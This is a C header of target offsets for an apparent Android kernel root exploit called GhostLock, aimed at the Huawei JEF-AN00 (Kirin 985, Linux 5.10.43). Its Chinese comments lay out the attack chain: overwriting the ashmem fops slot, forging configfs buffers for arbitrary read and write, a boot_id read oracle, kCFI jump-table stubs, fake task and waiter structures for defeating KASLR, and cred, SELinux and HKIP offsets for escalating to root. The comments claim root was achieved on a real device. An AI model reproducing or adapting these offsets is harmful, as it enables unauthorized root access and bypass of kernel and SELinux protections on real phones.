#ifndef OFFSET_H
#define OFFSET_H

/*
 * JEF-AN00 (Huawei nova 7 5G / Kirin 985) — Target Offsets
 * Kernel: Linux 5.10.43 aarch64 (HarmonyOS 4.2.0.121, user build)
 *
 * 所有 *_OFF 都是相对 _text (KIMAGE_TEXT_BASE) 的偏移。
 *
 * 数据来源（全部可复现，见 tools/derive_offsets.py）：
 *   1) kernel121.img 内的 kallsyms 全符号表（211,586 项；vmlinux-to-elf
 *      或修复后的 tools/extract_kallsyms.py 均可恢复）
 *   2) 镜像内的静态数据（init_task / init_cred / ashmem_misc / random_table）
 *      —— 用于反证结构体偏移（不需要 DWARF）
 *   3) NDK llvm-objdump 反汇编 —— 用于反证 configfs_buffer / selinux_state
 *      的内部偏移
 *
 * 与 OXF-AN00 / EBG-AN00 的关系：同为华为 5.10.43 分支，但 JEF 的 text/data
 * 布局不同，本 target 的每一项都按 JEF 的 kallsyms 与镜像静态数据单独校验，
 * **不能直接沿用 OXF / EBG 的二进制**。
 */

#define BUILD_VARIANT_LABEL "jef_an00_kirin985_v5.10-43_4.2"
#define GHOSTLOCK_VERSION_STRING "JEF-AN00 / 5.10.43 / 4.2.0.121"
#ifndef BUILD_FINGERPRINT
/* 仅用于日志；本机型实际指纹请用 `getprop ro.build.fingerprint` 覆盖 */
#define BUILD_FINGERPRINT                                                  \
  "HUAWEI/JEF-AN00/HWJEF:12/HUAWEIJEF-AN00/104.2.0.121C00:user/release-keys"
#endif

/* ---- Kernel image layout ---- */
#define KIMAGE_TEXT_BASE 0xffffffc010000000ULL
#define P0_PAGE_OFFSET 0xffffff8000000000ULL /* 39-bit VA PAGE_OFFSET */
/* BOOT.img 头部 (page 0x800) 明示：kernel_addr = 0x80000, tags = 0x66000000,
 * ramdisk = 0x66200000 → DRAM 基址 0、内核物理加载点 0x80000。
 * 真机已验证：pipe physrw done=1 root=1（见 docs/实测记录.md §3）。 */
#define P0_PHYS_OFFSET 0x00000000ULL
#define P0_KERNEL_PHYS_LOAD 0x00080000ULL

#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffff8200000000ULL /* 8GB DRAM 直接映射窗口 */
#define DIRECT_MAP_BASE 0xffffff8000000000ULL
#define DIRECT_MAP_END 0xffffff8200000000ULL
/* 39-bit VA / 4K pages / sizeof(struct page)=64：
 *   VMEMMAP_SIZE  = (_PAGE_END(39) - PAGE_OFFSET) >> 6 = 0x100000000
 *   VMEMMAP_START = -VMEMMAP_SIZE - SZ_2M = 0xfffffffefde00000
 * 仅作为回退值：vmemmap.c 会在运行时用 mem_section/max_pfn 探测真实基址。
 * （EBG 的 0xfffffffeffe00000 与 AN10 的 0xfffffffe00000000 都与该公式不符，
 *  本机型按公式取真值。） */
#define VMEMMAP_START 0xfffffffefde00000ULL

/* ---- ashmem ---- */
/* 镜像实证：ashmem_misc @ 0xffffffc013b9e1f8
 *   +0x00 minor = -1(MISC_DYNAMIC_MINOR)，+0x08 name → "ashmem"，
 *   +0x10 fops → 0xffffffc0130d6508 (= ashmem_fops)。
 * 所以写目标是 ashmem_misc+0x10。
 * ⚠ 不要照抄 OXF / EBG 的 fops 槽地址：那是别家内核的位置差分出来的，
 *   套到 JEF 不是 fops 槽（会野写）。 */
#define ASHMEM_MISC_FOPS_OFF 0x03b9e208ULL /* &ashmem_misc.fops */
#define ASHMEM_MISC_OFF 0x03b9e1f8ULL      /* ashmem_misc */
#define ASHMEM_FOPS_OFF 0x030d6508ULL      /* ashmem_fops */

/* 函数入口（kallsyms） */
#define ASHMEM_IOCTL_OFF 0x010da2acULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x010dae68ULL
#define ASHMEM_MMAP_OFF 0x010daeb4ULL
#define ASHMEM_OPEN_OFF 0x010db0e0ULL
#define ASHMEM_RELEASE_OFF 0x010db170ULL
#define ASHMEM_SHOW_FDINFO_OFF 0x010db2dcULL

/*
 * configfs — v5.10 用旧 .read/.write 接口。
 * 任意读伪造 configfs_buffer->page(+16)/count(+0) → .read 槽必须是
 * configfs_read_file；任意写伪造 ->bin_buffer(+72)/bin_buffer_size(+80) →
 * .write 槽必须是 configfs_write_bin_file。
 */
#define CONFIGFS_READ_ITER_OFF 0x0058a76cULL     /* configfs_read_file */
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x0058b670ULL /* configfs_write_bin_file */
/* 本 build 无 copy_splice_read（5.10 只导出 generic_file_splice_read），
 * 该槽在 GhostLock 链路里不使用 → 置 0。 */
#define COPY_SPLICE_READ_OFF 0x00000000ULL
#define NOOP_LLSEEK_OFF 0x0045f084ULL

/* ---- Kernel data objects (kallsyms) ---- */
#define INIT_TASK_OFF 0x036d4740ULL
#define ROOT_TASK_GROUP_OFF 0x03d20780ULL
#define INIT_CRED_OFF 0x036e45a0ULL
#define INIT_CRED (KIMAGE_TEXT_BASE + INIT_CRED_OFF)

#define MEMSTART_ADDR_OFF 0x02820378ULL
#define MEM_SECTION_OFF 0x03e95c40ULL
#define MAX_PFN_OFF 0x03e95ad0ULL
#define MEMBLOCK_OFF 0x03a97348ULL
#define SECURITY_HOOK_HEADS_OFF 0x028209f8ULL
#define SECURITY_HOOK_HEADS_LEN 0x000006b0UL /* .. selinux_hooks @0x26210a8 */
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define TASK_STRUCT_CACHEP_OFF 0x03d1d9c8ULL
#define CRED_JAR_SYM_OFF 0x03d1e6d0ULL
#define CRED_JAR_SYM (KIMAGE_TEXT_BASE + CRED_JAR_SYM_OFF)
#define MM_CACHEP_OFF 0x03d1d9c0ULL
#define DATA_DUMP_LO 0x036b3000ULL /* _sdata */
#define DATA_DUMP_HI 0x0445a170ULL /* __bss_stop (_end = 0x4300000) */
#define SLAB_CACHES_OFF 0x03a943d0ULL
#define CORE_PATTERN_OFF 0x03aa2b08ULL
#define RUNQUEUES_OFF 0x03698800ULL
#define PER_CPU_OFFSET_OFF 0x036c35f0ULL /* __per_cpu_offset */
#define PER_CPU_OFFSET (KIMAGE_TEXT_BASE + PER_CPU_OFFSET_OFF)
#define CPU_POSSIBLE_MASK_OFF 0x036c2e08ULL /* __cpu_possible_mask */
#define CPU_POSSIBLE_MASK (KIMAGE_TEXT_BASE + CPU_POSSIBLE_MASK_OFF)
#define PANIC_ON_WARN_OFF 0x036c2de4ULL

/* ---- extra kernel data symbols used by gate / diag ---- */
#define SIG_ENFORCE_OFF 0x03a747d8ULL
#define MODULES_DISABLED_OFF 0x03e8fc14ULL
#define MODULE_BLACKLIST_OFF 0x03e8fc18ULL
#define PANIC_ON_OOPS_OFF 0x036dd0d8ULL
#define VABITS_ACTUAL_OFF 0x03d18810ULL
#define SELINUX_BLOB_SIZES_OFF 0x02821088ULL

#define KMALLOC_CACHES_OFF 0x028204d0ULL
#define ANON_PIPE_BUF_OPS_OFF 0x0303c788ULL

/* ---- SELinux ---- */
/* selinux_state @ 0xffffffc013eadb88（.bss，启动时 memset 0x78）。
 * 本 build CONFIG_SECURITY_SELINUX_DEVELOP=n：getenforce 恒返回 1（见
 * get_selinux_enforcing @0x108f8460 = `mov w0,#1; ret`），没有全局
 * permissive 开关，只能重定向 policydb。
 * 布局（security_compute_av @0x108e1754 反汇编）：
 *   state+0x48 = selinux_avc *avc  (`ldr x0,[x24,#0x48]`)
 *   state+0x50 = selinux_policy *policy (`add x9,x0,#0x50` + ldar)
 *   policy+0x238 = policydb.permissive_map (`ldr x10,[x21,#0x238]`) */
#define SELINUX_ENFORCING_OFF 0x03eadb88ULL /* == SELINUX_STATE_OFF（enforcing @+0） */
#define SELINUX_STATE_OFF 0x03eadb88ULL
#define SELINUX_POLICY_OFF 0x50ULL
/* selinux_avc @ 0xffffffc013eac340（selinux_init 反汇编实证：
 *   memset(avc+8, 0, 0x1800); avc[0]=0x200; *(u32*)(avc+0x180c)=0;
 *   *(u32*)(avc+0x1808)=0;） */
#define SELINUX_AVC_OFF 0x03eac340ULL
#define AVC_SLOTS_OFF 0x08ULL
#define AVC_ACTIVE_NODES_OFF 0x180cULL

/* audit_initialized / audit_enabled (.bss) */
#define AUDIT_INITIALIZED_OFF 0x03e90640ULL
#define AUDIT_ENABLED_OFF 0x03e90644ULL

/* ---- Convenience macros ---- */
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define MEM_SECTION (KIMAGE_TEXT_BASE + MEM_SECTION_OFF)
#define MAX_PFN (KIMAGE_TEXT_BASE + MAX_PFN_OFF)
#define MEMSTART_ADDR (KIMAGE_TEXT_BASE + MEMSTART_ADDR_OFF)
#define KIMG_ADDR(off) (KIMAGE_TEXT_BASE + (off))

/* ---- kCFI canonical (.cfi_jt) 地址 ----
 * CONFIG_CFI_CLANG=y：间接调用的函数指针必须写成 .cfi_jt 桩，不能是函数
 * 原始入口。下面每个值都直接取自 kallsyms 里的 `<func>.cfi_jt` 符号。 */
#define ASHMEM_IOCTL_JT_OFF 0x026298c0ULL
#define ASHMEM_COMPAT_IOCTL_JT_OFF 0x026298c4ULL
#define ASHMEM_MMAP_JT_OFF 0x02623d30ULL
#define ASHMEM_OPEN_JT_OFF 0x0262a124ULL
#define ASHMEM_RELEASE_JT_OFF 0x0262a128ULL
#define ASHMEM_SHOW_FDINFO_JT_OFF 0x02613da8ULL
#define ASHMEM_LLSEEK_JT_OFF 0x02612f58ULL
#define CONFIGFS_READ_FILE_JT_OFF 0x026221b8ULL
#define CONFIGFS_WRITE_BIN_FILE_JT_OFF 0x02622568ULL
#define NOOP_LLSEEK_JT_OFF 0x02612ef0ULL

#define ASHMEM_IOCTL_JT (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_JT_OFF)
#define ASHMEM_COMPAT_IOCTL_JT (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_JT_OFF)
#define ASHMEM_MMAP_JT (KIMAGE_TEXT_BASE + ASHMEM_MMAP_JT_OFF)
#define ASHMEM_OPEN_JT (KIMAGE_TEXT_BASE + ASHMEM_OPEN_JT_OFF)
#define ASHMEM_RELEASE_JT (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_JT_OFF)
#define ASHMEM_SHOW_FDINFO_JT (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_JT_OFF)
#define ASHMEM_LLSEEK_JT (KIMAGE_TEXT_BASE + ASHMEM_LLSEEK_JT_OFF)
#define CONFIGFS_READ_FILE_JT (KIMAGE_TEXT_BASE + CONFIGFS_READ_FILE_JT_OFF)
#define CONFIGFS_WRITE_BIN_FILE_JT (KIMAGE_TEXT_BASE + CONFIGFS_WRITE_BIN_FILE_JT_OFF)
#define NOOP_LLSEEK_JT (KIMAGE_TEXT_BASE + NOOP_LLSEEK_JT_OFF)

/* ---- SKB ---- */
#ifndef SKB_DATA_DELTA
#define SKB_DATA_DELTA (-0xe80LL)
#endif

/* ---- SLIDE (KASLR) ---- */
#define SLIDE_FAKE_WAITER_PRIO 0
#define SLIDE_WAITER_WAKE_STATE 0
#define SLIDE_LOCK_OWNER_VALUE 1ULL
#define SLIDE_USE_FAKE_TASK 1
#define SLIDE_TRACEFS_EVENT_ID 60

#define SLIDE_NFULNL_LOGGER_OFF 0x036c8838ULL
#define SLIDE_LOGGERS_0_1_OFF 0x036c8768ULL /* loggers[0][1] = loggers+8 */
/* random_table[4].data（"boot_id" 那一项的 data 槽）：镜像实证
 *   0xffffffc013b66ec8 内 8 字节 = 0xffffffc013ed29a4 (= sysctl_bootid)
 * 这是 boot_id oracle 的落点：把它改成 &ashmem_misc.fops，
 * cat /proc/sys/kernel/random/boot_id 就能读出该地址的前 8 字节。 */
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x03b66ec8ULL /* random_table[4].data */
#define SLIDE_SYSCTL_BOOTID_OFF 0x03ed29a4ULL       /* sysctl_bootid[16] */
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF

#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/* worker_thread 里 `bl schedule` (@0xffffffc010104b20) 的返回地址。 */
#define SLIDE_TRACEFS_WORKER_CALLER_OFF 0x00104b24ULL

/* ---- Fake page layout (32KB order-3 page) ---- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---- rt_mutex_waiter (v5.10, sizeof=80) ---- */
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x18
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x30
#define FAKE_WAITER_LOCK_OFF 0x38
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* ---- task_struct ----
 * 镜像实证（init_task @0xffffffc0136d4740 静态数据）：
 *   +0x538 tasks → 自身；+0x640 pid = 0；+0x644 tgid = 0；
 *   +0x7f8 real_cred = init_cred；+0x800 cred = init_cred；
 *   +0x810 comm = "swapper"；+0x900 pi_blocked_on = 0。
 * 与 EBG 完全一致（AN10 是另一套 -0x40）。
 * 反汇编旁证：commit_creds 读 [SP_EL0+0x7f8]/[SP_EL0+0x800]；
 * remove_waiter 里 `str xzr,[current+0x900]`。 */
#define TS_TASKS_OFF 0x0538
#define TS_PID_OFF 0x0640
#define TS_TGID_OFF 0x0644
#define TS_REAL_CRED_OFF 0x07f8
#define TS_CRED_OFF 0x0800
#define TS_COMM_OFF 0x0810
#define TS_PI_BLOCKED_ON_OFF 0x0900
#define TS_WALK_START (TS_TASKS_OFF + 8)             /* 0x540 */
#define TS_WALK_END (TS_TASKS_OFF + 0x2b8)           /* 0x7f0 */
#define TS_BLIND_START (TS_COMM_OFF + 8)             /* 0x818 */
#define TS_BLIND_END (TS_PI_BLOCKED_ON_OFF + 0x400)  /* 0xd00 */

/* ---- task_struct 内部字段（remove_waiter 反汇编实证）----
 *   pi_lock +0x8d4 (`add x21,x19,#0x8d4`)、pi_top_task +0x8f0
 *   (`ldr x9,[x21,#0x8f0]`)、pi_blocked_on +0x900 (`str xzr,[x19,#0x900]`)。
 * 其余（prio/normal_prio/on_rq/cpus_ptr/task_group）与 EBG 同一内核分支，
 * 结构体布局一致。 */
#define FAKE_TASK_USAGE_OFF 0x0028
#define FAKE_TASK_PRIO_OFF 0x0124
#define FAKE_TASK_NORMAL_PRIO_OFF 0x012c
#define FAKE_TASK_TASK_GROUP_OFF 0x0448
#define FAKE_TASK_PI_LOCK_OFF 0x08d4
#define FAKE_TASK_PI_WAITERS_OFF 0x08e8
#define FAKE_TASK_PI_TOP_TASK_OFF 0x08f0
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x0900
#define FAKE_TASK_STATE_OFF 0x0018
#define FAKE_TASK_ON_RQ_OFF 0x04a4
#define FAKE_TASK_CPUS_PTR_OFF 0x04a8

/* ---- struct cred（镜像实证：init_cred 静态内容）----
 *   +0x00 usage = 4；+0x04 uid = 0；+0x08 gid；+0x0c suid；+0x10 sgid；
 *   +0x14 euid；+0x18 egid；+0x1c fsuid；+0x20 fsgid；
 *   +0x28 cap_inheritable = 0；+0x30 permitted = +0x38 effective =
 *   +0x40 bset = 0x1ffffffffff（41 caps）；+0x48 ambient = 0；
 *   +0x78 security = 0（init_cred 无 blob）；+0x88 user_ns = init_user_ns。
 * 注意：CRED_UID_OFF 沿用上游的 0x00（fops.c 里它只用于打印和对
 * 我们自己伪造页里的 fobj 写 0x40000000，uid 家族由 +0x04/0x0c/0x14/0x1c
 * 显式清零），真正的 uid 字段在 +0x04。 */
#define CRED_UID_OFF 0x00
#define CRED_CAP_INHERITABLE_OFF 0x28
#define CRED_CAP_PERMITTED_OFF 0x30
#define CRED_CAP_EFFECTIVE_OFF 0x38
#define CRED_CAP_BSET_OFF 0x40
#define CRED_CAP_AMBIENT_OFF 0x48
#define CRED_SECURITY_OFF 0x78
#define CRED_USER_NS_OFF 0x88

/* ---- configfs_buffer（configfs_read_file @0x5931cc / write_bin @0x5940d0
 * 反汇编实证：page +0x10 / needs_read_fill +0x40 / read_in_progress +0x44 /
 * write_in_progress +0x45 / bin_buffer +0x48 / bin_buffer_size +0x50 /
 * cb_max_size +0x54 / item +0x58 / owner +0x60） */
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 64
#define CFG_BIN_BUFFER_OFF 72
#define CFG_BIN_BUFFER_SIZE_OFF 80
#define CFG_CB_MAX_SIZE_OFF 84

/* ---- struct page ---- */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

/* ---- pipe ---- */
#define PIPE_BUFFER_SLOTS 32
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

/* ---- file_operations (v5.10, sizeof=0x120) ---- */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x50
#define FOPS_COMPAT_IOCTL_OFF 0x58
#define FOPS_MMAP_OFF 0x60
#define FOPS_OPEN_OFF 0x70
#define FOPS_RELEASE_OFF 0x80
#define FOPS_SPLICE_READ_OFF 0xC8
#define FOPS_SHOW_FDINFO_OFF 0xE0

/* ---- miscdevice ---- */
#define MISC_MINOR_OFF 0x00
#define MISC_NAME_OFF 0x08
#define MISC_FOPS_OFF 0x10

/* ---- HKIP root bitmaps (kallsyms: hkip_uid_root_bits/hkip_gid_root_bits
 *      @0x142b0000 / 0x142b1000，均在 _end=0x14300000 之内) ---- */
#define HKIP_UID_ROOT_BITS_OFF 0x0441b000ULL
#define HKIP_GID_ROOT_BITS_OFF 0x0441c000ULL

/* ---- 杂项 ---- */
#define MEMBLOCK_MEM_CNT_OFF 0x0010
#define MEMBLOCK_MEM_TOTAL_OFF 0x0020
#define MEMBLOCK_MEM_REGIONS_OFF 0x0028
#define MEMBLOCK_REGION_SIZE 0x0018
#define CORE_PATTERN_LEN 128
#define MM_STRUCT_SZ 960
#define MM_CPU_PARTIAL 13
#define KSNITCH_COLLISIONS 4
#define CFI_MAX_ATTEMPTS 16
#define WLZ_DRAM_PHYS_BASE 0x0000000080000000ULL

#endif
